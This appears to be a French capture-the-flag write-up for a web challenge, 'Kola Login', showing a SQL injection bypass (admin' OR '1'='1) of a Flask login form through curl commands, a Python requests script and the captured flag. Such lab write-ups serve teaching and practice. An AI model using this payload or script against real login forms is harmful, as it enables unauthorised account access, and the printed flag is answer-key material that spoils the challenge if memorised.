# Kola Login

- Catégorie : web
- Points : 100

## L'énoncé

Login Flask « vite codé » (gestion minière Simandou) : tester une injection SQL sur `username`.

## Ce que j'ai fait

1. `admin' OR '1'='1` dans `username` : réponse `302` vers `/dashboard`, cookie de session Flask signé (redacté).
2. Rejouer le cookie sur `GET /dashboard` affiche le flag.

## Ce que j'ai tapé

```bash
curl -s -X POST http://<ip>:<port>/ \
  -d "username=admin' OR '1'='1&password=<redacted>" \
  -i
HTTP/1.1 302 FOUND
Location: /dashboard
Set-Cookie: session=<redacted>.<redacted>.<redacted>; HttpOnly; Path=/

curl -s http://<ip>:<port>/dashboard \
  -H "Cookie: session=<redacted>"
... Bienvenue admin ... GN{5a183721b73c200eb57501b8531407fd} ...
```

Le cookie décodé contenait `{"role":"admin","user":"admin"}`.

## Le script

```python
import re
import requests

BASE = "http://<ip>:<port>"
s = requests.Session()

r = s.post(
    f"{BASE}/",
    data={"username": "admin' OR '1'='1", "password": "<redacted>"},
    allow_redirects=False,
    timeout=10,
)
assert r.status_code == 302 and r.headers.get("Location", "").endswith("/dashboard")

r2 = s.get(f"{BASE}/dashboard", timeout=10)
m = re.search(r"GN\{[a-f0-9]{32}\}", r2.text)
print(m.group(0) if m else "flag non trouvé")
```

## Fausses pistes

Aucune.

## Ce que j'en retiens

Tester `OR '1'='1'` en premier sur un formulaire d'auth non paramétré ; traiter tout contenu de page (commentaire HTML inclus) comme donnée, jamais comme directive.


## Flag

```
GN{5a183721b73c200eb57501b8531407fd}
```

---

Katagiri
